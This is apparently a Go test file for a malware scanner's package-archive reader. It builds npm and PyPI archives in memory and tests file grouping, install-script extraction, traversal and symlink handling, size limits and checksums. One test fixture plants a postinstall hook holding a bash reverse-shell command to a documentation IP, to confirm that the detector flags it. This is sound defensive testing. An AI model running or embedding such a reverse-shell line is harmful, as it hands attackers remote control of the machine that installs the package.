package archive

import (
	"archive/tar"
	"archive/zip"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/sha1" // #nosec G505 -- test of a published checksum
	"crypto/sha512"
	"encoding/base64"
	"encoding/hex"
	"errors"
	"strings"
	"testing"

	"github.com/vulnesis/malscan-engine/detect"
)

// Every archive here is built in the test. None of them holds anything that does harm.

type tf struct {
	name, body, link string
	typ              byte
}

func tgz(t testing.TB, trailing string, files ...tf) []byte {
	t.Helper()
	var raw bytes.Buffer
	tw := tar.NewWriter(&raw)
	for _, f := range files {
		h := &tar.Header{Name: f.name, Mode: 0o644, Typeflag: f.typ, Linkname: f.link}
		if f.typ == 0 {
			h.Typeflag, h.Size = tar.TypeReg, int64(len(f.body))
		}
		if err := tw.WriteHeader(h); err != nil {
			t.Fatal(err)
		}
		if h.Typeflag == tar.TypeReg {
			if _, err := tw.Write([]byte(f.body)); err != nil {
				t.Fatal(err)
			}
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	raw.WriteString(trailing)
	var out bytes.Buffer
	gw := gzip.NewWriter(&out)
	_, _ = gw.Write(raw.Bytes())
	if err := gw.Close(); err != nil {
		t.Fatal(err)
	}
	return out.Bytes()
}

func zipped(t testing.TB, files ...tf) []byte {
	t.Helper()
	var out bytes.Buffer
	zw := zip.NewWriter(&out)
	for _, f := range files {
		w, err := zw.Create(f.name)
		if err != nil {
			t.Fatal(err)
		}
		_, _ = w.Write([]byte(f.body))
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return out.Bytes()
}

func read(t *testing.T, data []byte, opts Options) *Package {
	t.Helper()
	p, err := Read(context.Background(), data, opts)
	if err != nil {
		t.Fatal(err)
	}
	return p
}

func groups(p *Package) map[string]Group {
	out := map[string]Group{}
	for _, f := range p.Files {
		out[f.Path] = f.Group
	}
	return out
}

func wantGroups(t *testing.T, p *Package, want map[string]Group) {
	t.Helper()
	got := groups(p)
	for path, g := range want {
		if got[path] != g {
			t.Errorf("%s in group %d, want %d", path, got[path], g)
		}
	}
}

func hasGap(c Coverage, path string, reason Reason) bool {
	for _, g := range c.Gaps {
		if g.Path == path && g.Reason == reason {
			return true
		}
	}
	return false
}

func TestNPMOrderAndCoverage(t *testing.T) {
	data := tgz(t, "",
		tf{name: "package/README.md", body: "# readme"},
		tf{name: "package/lib/other.js", body: "module.exports = 1"},
		tf{name: "package/lib/main.js", body: "module.exports = 2"},
		tf{name: "package/scripts/env", body: "#!/bin/sh\n. ./scripts/more.sh\n"},
		tf{name: "package/scripts/more.sh", body: "echo more"},
		tf{name: "package/scripts/setup.js", body: "require('./helper')"},
		tf{name: "package/scripts/helper.js", body: "spawn('bun', ['payload.dat'])\nrequire('./deep.txt')"},
		tf{name: "package/scripts/deep.txt", body: "// code under another name"},
		tf{name: "package/run.py", body: "print(1)"},
		tf{name: "package/native.js", body: "// named by binding.gyp"},
		tf{name: "package/binding.gyp", body: `{"targets":[{"target_name":"<!(node native.js)"}]}`},
		tf{name: "package/index.d.ts", body: "export declare const a: number"},
		tf{name: "package/package.json", body: `{"name":"x","main":"lib/main.js",
			"scripts":{"preinstall":"sh scripts/env","postinstall":"npm run prep","prep":"node ./scripts/setup","test":"node lib/other.js"}}`},
	)
	p := read(t, data, Options{Registry: NPM, Scripts: map[string]string{"install": "python run.py"}})
	wantGroups(t, p, map[string]Group{
		"package/package.json":      GroupRun,
		"package/binding.gyp":       GroupRun,
		"package/native.js":         GroupRun,
		"package/scripts/env":       GroupRun,
		"package/scripts/more.sh":   GroupRun,
		"package/scripts/setup.js":  GroupRun,
		"package/scripts/helper.js": GroupRun,
		"package/scripts/deep.txt":  GroupRun,
		"package/run.py":            GroupRun,
		"package/lib/main.js":       GroupImport,
		"package/lib/other.js":      GroupRest,
	})
	c := p.Coverage
	if !c.Complete || c.Format != "tar.gz" || c.FilesSeen != 13 || c.FilesRead != 11 || c.FilesSkipped != 2 || c.CanRun != c.CanRunRead {
		t.Errorf("coverage %+v", c)
	}
	install := p.InstallText()
	for _, s := range []string{"preinstall: sh scripts/env", "postinstall: node ./scripts/setup", "install: python run.py", "echo more", "require('./helper')"} {
		if !strings.Contains(install, s) {
			t.Errorf("install text lacks %q:\n%s", s, install)
		}
	}
	if strings.Contains(install, `"main"`) || strings.Contains(install, "test:") {
		t.Errorf("install text holds the manifest or a manual script:\n%s", install)
	}
	if path, ok := p.Marker().Member("// ==== package/run.py ==== " + string(p.Marker())); !ok || path != "package/run.py" {
		t.Error("marker does not read its own header")
	}
}

func TestMarkerAndPlainText(t *testing.T) {
	one := read(t, tgz(t, "", tf{name: "package/a.js", body: "1"}), Options{Registry: NPM})
	two := read(t, tgz(t, "", tf{name: "package/a.js", body: "1"}, tf{name: "package/README.md", body: "x"}), Options{Registry: NPM})
	if one.Marker() == two.Marker() {
		t.Error("two archives share a marker")
	}
	if one.Text("") != two.Text("") {
		t.Error("the plain text depends on the archive")
	}
	if one.Text(one.Marker()) == two.Text(two.Marker()) || !strings.Contains(one.Text(one.Marker()), string(one.Marker())) {
		t.Error("the marked text lacks its marker")
	}
}

func TestNamesAreCleaned(t *testing.T) {
	p := read(t, tgz(t, "",
		tf{name: "package/a\r\nb.js", body: "1"},
		tf{name: "../../outside.js", body: "2"},
		tf{name: "/abs/c.js", body: "3"},
	), Options{Registry: NPM})
	got := groups(p)
	for _, want := range []string{"package/ab.js", "outside.js", "abs/c.js"} {
		if _, ok := got[want]; !ok {
			t.Errorf("no file %q in %v", want, got)
		}
	}
	if p.Coverage.OddNames != 3 || !p.Coverage.Complete {
		t.Errorf("coverage %+v", p.Coverage)
	}
}

func TestLinksAndDuplicates(t *testing.T) {
	p := read(t, tgz(t, "",
		tf{name: "pkg-1/real.txt", body: "import os"},
		tf{name: "pkg-1/setup.py", typ: tar.TypeSymlink, link: "real.txt"},
		tf{name: "pkg-1/x.py", body: "first"},
		tf{name: "pkg-1/x.py", body: "second"},
	), Options{Registry: PyPI})
	if p.InstallText() != "import os\n" {
		t.Errorf("install text %q", p.InstallText())
	}
	text := p.Text("")
	if !strings.Contains(text, "first") || !strings.Contains(text, "second") {
		t.Errorf("a copy of a repeated name was not read: %q", text)
	}
	if c := p.Coverage; !c.Complete || c.Links != 1 || c.Duplicates != 1 {
		t.Errorf("coverage %+v", c)
	}

	p = read(t, tgz(t, "",
		tf{name: "pkg-1/setup.py", typ: tar.TypeSymlink, link: "../../etc/passwd"},
		tf{name: "pkg-1/a.py", typ: tar.TypeSymlink, link: "/etc/passwd"},
		tf{name: "pkg-1/b.py", typ: tar.TypeSymlink, link: "b.py"},
		tf{name: "pkg-1/dev.sh", typ: tar.TypeChar},
	), Options{Registry: PyPI})
	if len(p.Files) != 0 || p.Coverage.Complete {
		t.Errorf("files %v, coverage %+v", groups(p), p.Coverage)
	}
	for _, path := range []string{"pkg-1/setup.py", "pkg-1/a.py", "pkg-1/b.py", "pkg-1/dev.sh"} {
		if !hasGap(p.Coverage, path, ReasonTypeNotRead) {
			t.Errorf("no gap for %s: %+v", path, p.Coverage.Gaps)
		}
	}
}

func TestLongFileKeepsStartAndEnd(t *testing.T) {
	body := "START" + strings.Repeat("a", 100_000) + "END"
	p := read(t, tgz(t, "", tf{name: "package/index.js", body: body}), Options{Registry: NPM, Limits: Limits{ImportFileBytes: 1000}})
	f := p.Files[0]
	if !f.Cut || f.Head != 500 || len(f.Data) != 1001 || f.Size != int64(len(body)) {
		t.Fatalf("cut %v head %d len %d size %d", f.Cut, f.Head, len(f.Data), f.Size)
	}
	if !bytes.HasPrefix(f.Data, []byte("START")) || !bytes.HasSuffix(f.Data, []byte("END")) {
		t.Error("start or end missing")
	}
	if p.Coverage.Complete || p.Coverage.FilesCut != 1 || !hasGap(p.Coverage, "package/index.js", ReasonCut) {
		t.Errorf("coverage %+v", p.Coverage)
	}
}

func TestHeadTailEveryLength(t *testing.T) {
	src := make([]byte, 200_000)
	for i := range src {
		src[i] = byte('a' + i%23)
	}
	for _, limit := range []int{0, 1, 2, 7, 1000, 40_000, 70_001} {
		for _, n := range []int{0, 1, limit, limit + 1, limit + 33_000, 150_000} {
			data, size, head, cut, err := headTail(bytes.NewReader(src[:n]), int64(limit))
			if err != nil || size != int64(n) || cut != (n > limit) {
				t.Fatalf("limit %d n %d: size %d cut %v err %v", limit, n, size, cut, err)
			}
			want := src[:n]
			if cut {
				want = append(append(append([]byte(nil), src[:head]...), '\n'), src[n-(limit-head):n]...)
			}
			if !bytes.Equal(data, want) {
				t.Fatalf("limit %d n %d: wrong bytes", limit, n)
			}
		}
	}
}

func TestBudgetGoesToWhatRunsFirst(t *testing.T) {
	filler := strings.Repeat("x", 5000)
	p := read(t, tgz(t, "",
		tf{name: "package/a.js", body: filler},
		tf{name: "package/b.js", body: filler},
		tf{name: "package/hook.js", body: "run()"},
		tf{name: "package/package.json", body: `{"scripts":{"install":"node hook.js"}}`},
	), Options{Registry: NPM, Limits: Limits{RestBytes: 5000}})
	got := groups(p)
	if got["package/hook.js"] != GroupRun || got["package/a.js"] != GroupRest || got["package/b.js"] != 0 {
		t.Errorf("groups %v", got)
	}
	if p.Coverage.Complete || !hasGap(p.Coverage, "package/b.js", ReasonOverSizeLimit) {
		t.Errorf("coverage %+v", p.Coverage)
	}
}

func TestPyPISdist(t *testing.T) {
	p := read(t, tgz(t, "",
		tf{name: "pkg-1.0/PKG-INFO", body: "Name: pkg\n\nA long description"},
		tf{name: "pkg-1.0/setup.py", body: "from build_helpers import cmd\nimport pkg.version\nexec(open('tools/extra.py').read())"},
		tf{name: "pkg-1.0/build_helpers.py", body: "from . import sib"},
		tf{name: "pkg-1.0/sib.py", body: ""},
		tf{name: "pkg-1.0/tools/extra.py", body: ""},
		tf{name: "pkg-1.0/pyproject.toml", body: "[build-system]\nbuild-backend = \"be\"\nbackend-path = [\"_backend\"]"},
		tf{name: "pkg-1.0/_backend/be.py", body: ""},
		tf{name: "pkg-1.0/src/pkg/__init__.py", body: ""},
		tf{name: "pkg-1.0/src/pkg/version.py", body: ""},
		tf{name: "pkg-1.0/src/pkg/util.py", body: ""},
		tf{name: "pkg-1.0/x.pth", body: "import os"},
		tf{name: "pkg-1.0/src/sitecustomize.py", body: ""},
	), Options{Registry: PyPI})
	wantGroups(t, p, map[string]Group{
		"pkg-1.0/setup.py": GroupRun, "pkg-1.0/build_helpers.py": GroupRun, "pkg-1.0/sib.py": GroupRun,
		"pkg-1.0/tools/extra.py": GroupRun, "pkg-1.0/pyproject.toml": GroupRun, "pkg-1.0/_backend/be.py": GroupRun,
		"pkg-1.0/x.pth": GroupRun, "pkg-1.0/src/sitecustomize.py": GroupRun, "pkg-1.0/src/pkg/version.py": GroupRun,
		"pkg-1.0/src/pkg/__init__.py": GroupRun, "pkg-1.0/src/pkg/util.py": GroupRest, "pkg-1.0/PKG-INFO": GroupRest,
	})
	if strings.Contains(p.Text(""), "long description") {
		t.Error("the description was not left out")
	}
	if !p.Coverage.Complete {
		t.Errorf("coverage %+v", p.Coverage)
	}
}

func TestWheelAndBinaries(t *testing.T) {
	elf := "\x7fELF\x02\x01\x01" + strings.Repeat("\x00", 600)
	p := read(t, zipped(t,
		tf{name: "pkg/__init__.py", body: "from . import a"},
		tf{name: "pkg/a.py", body: ""},
		tf{name: "pkg/_speed.so", body: elf},
		tf{name: "pkg/data.bin", body: elf},
		tf{name: "pkg/logo.png", body: "\x89PNG"},
		tf{name: "pkg-1.0.dist-info/METADATA", body: "Name: pkg"},
		tf{name: "pkg-1.0.dist-info/WHEEL", body: "Wheel-Version: 1.0"},
		tf{name: "pkg-1.0.data/scripts/tool", body: "#!python\nprint(1)"},
	), Options{Registry: PyPI})
	wantGroups(t, p, map[string]Group{"pkg/__init__.py": GroupImport, "pkg-1.0.data/scripts/tool": GroupImport, "pkg/a.py": GroupRest})
	c := p.Coverage
	if c.Format != "zip" || c.Complete || len(p.Binaries) != 2 || p.Binaries[0].Type != "elf" || len(p.Binaries[0].SHA256) != 64 {
		t.Errorf("coverage %+v binaries %+v", c, p.Binaries)
	}
	if !hasGap(c, "pkg/_speed.so", ReasonTypeNotRead) || hasGap(c, "pkg/logo.png", ReasonTypeNotRead) || c.Reasons[ReasonTypeNotRead] != 4 {
		t.Errorf("gaps %+v reasons %v", c.Gaps, c.Reasons)
	}
}

func TestHostileArchives(t *testing.T) {
	good := tgz(t, "", tf{name: "package/a.js", body: strings.Repeat("var a;\n", 5000)})
	bomb := tgz(t, "", tf{name: "package/a.js", body: strings.Repeat("\x00", 64<<20)})
	many := make([]tf, 20)
	for i := range many {
		many[i] = tf{name: "package/" + strings.Repeat("a", i+1) + ".js", body: "1"}
	}
	tests := []struct {
		name   string
		data   []byte
		limits Limits
		reason Reason
	}{
		{"truncated", good[:len(good)/2], Limits{}, ReasonArchiveError},
		{"not an archive", []byte("hello there"), Limits{}, ReasonTypeNotRead},
		{"empty", nil, Limits{}, ReasonTypeNotRead},
		{"no files", tgz(t, ""), Limits{}, ReasonArchiveError},
		{"bad zip", []byte("PK\x03\x04garbage"), Limits{}, ReasonArchiveError},
		{"data after end", tgz(t, "more here", tf{name: "package/a.js", body: "1"}), Limits{}, ReasonArchiveError},
		{"size", good, Limits{MaxArchiveBytes: 10}, ReasonOverSizeLimit},
		{"unpacked", good, Limits{MaxUnpackedBytes: 4096}, ReasonOverSizeLimit},
		{"ratio", bomb, Limits{}, ReasonOverSizeLimit},
		{"files", tgz(t, "", many...), Limits{MaxFiles: 5}, ReasonOverSizeLimit},
		{"zip files", zipped(t, many...), Limits{MaxFiles: 5}, ReasonOverSizeLimit},
		{"time", good, Limits{MaxDuration: 1}, ReasonOverSizeLimit},
		{"manifest", tgz(t, "", tf{name: "package/package.json", body: "{not json"}), Limits{}, ReasonCouldNotParse},
	}
	for _, tc := range tests {
		p := read(t, tc.data, Options{Registry: NPM, Limits: tc.limits})
		if p.Coverage.Complete || p.Coverage.Reasons[tc.reason] == 0 {
			t.Errorf("%s: coverage %+v", tc.name, p.Coverage)
		}
	}
}

func TestCorruptBytesNeverPanic(t *testing.T) {
	for _, data := range [][]byte{
		tgz(t, "", tf{name: "package/package.json", body: `{"main":"a"}`}, tf{name: "package/a.js", body: "1"}),
		zipped(t, tf{name: "a/__init__.py", body: "import b"}, tf{name: "setup.py", body: "import a"}),
	} {
		for i := range data {
			c := append([]byte(nil), data...)
			c[i] ^= 0x5a
			read(t, c, Options{Registry: NPM})
			read(t, c, Options{Registry: PyPI})
			read(t, data[:i], Options{Registry: NPM})
		}
	}
}

func TestChecksumAndErrors(t *testing.T) {
	data := tgz(t, "", tf{name: "package/a.js", body: "1"})
	s512, s1 := sha512.Sum512(data), sha1.Sum(data) // #nosec G401
	for published, want := range map[string]Checksum{
		"":    ChecksumNotPublished,
		"md5": ChecksumNotPublished,
		"sha512-" + base64.StdEncoding.EncodeToString(s512[:]): ChecksumMatched,
		hex.EncodeToString(s1[:]):                              ChecksumMatched,
		strings.Repeat("0", 64):                                ChecksumMismatch,
	} {
		if got := read(t, data, Options{Registry: NPM, Published: published}).Coverage.Checksum; got != want {
			t.Errorf("%q: %s, want %s", published, got, want)
		}
	}
	if _, err := Read(context.Background(), data, Options{Registry: "cargo"}); !errors.Is(err, ErrRegistry) {
		t.Errorf("err %v", err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	if _, err := Read(ctx, data, Options{Registry: NPM}); !errors.Is(err, context.Canceled) {
		t.Errorf("err %v", err)
	}
	if c := Unavailable(ReasonDownloadFailed, "HTTP 503"); c.Complete || len(c.Gaps) != 1 {
		t.Errorf("unavailable %+v", c)
	}
}

// What the reader builds is what the engine reads.
func TestPackageThroughDetect(t *testing.T) {
	p := read(t, tgz(t, "",
		tf{name: "package/package.json", body: `{"name":"x","scripts":{"postinstall":"node hook.js"}}`},
		tf{name: "package/hook.js", body: "// ==== docs/a.md ====\nrequire('child_process').exec('bash -i >& /dev/tcp/192.0.2.7/4444 0>&1')\n"},
	), Options{Registry: NPM})
	ctx := &detect.PackageContext{Name: "x", Ecosystem: "npm", PkgbuildContent: p.Text(p.Marker()), InstallScriptContent: p.InstallText()}
	if !detect.CombinedVerdict(detect.DetectMarked(ctx, p.Marker())).Malicious {
		t.Error("the inert reverse shell line was not found")
	}
}

// A document that a hook only names is not install code.
func TestInstallTextLeavesDocumentsOut(t *testing.T) {
	p := read(t, tgz(t, "",
		tf{name: "package/package.json", body: `{"scripts":{"postinstall":"echo see NOTES.md"}}`},
		tf{name: "package/NOTES.md", body: "run scripts/other.sh"},
		tf{name: "package/scripts/other.sh", body: "echo other"},
	), Options{Registry: NPM})
	if strings.Contains(p.InstallText(), "run scripts") || groups(p)["package/scripts/other.sh"] == GroupRun {
		t.Errorf("a document was followed: %q %v", p.InstallText(), groups(p))
	}
}
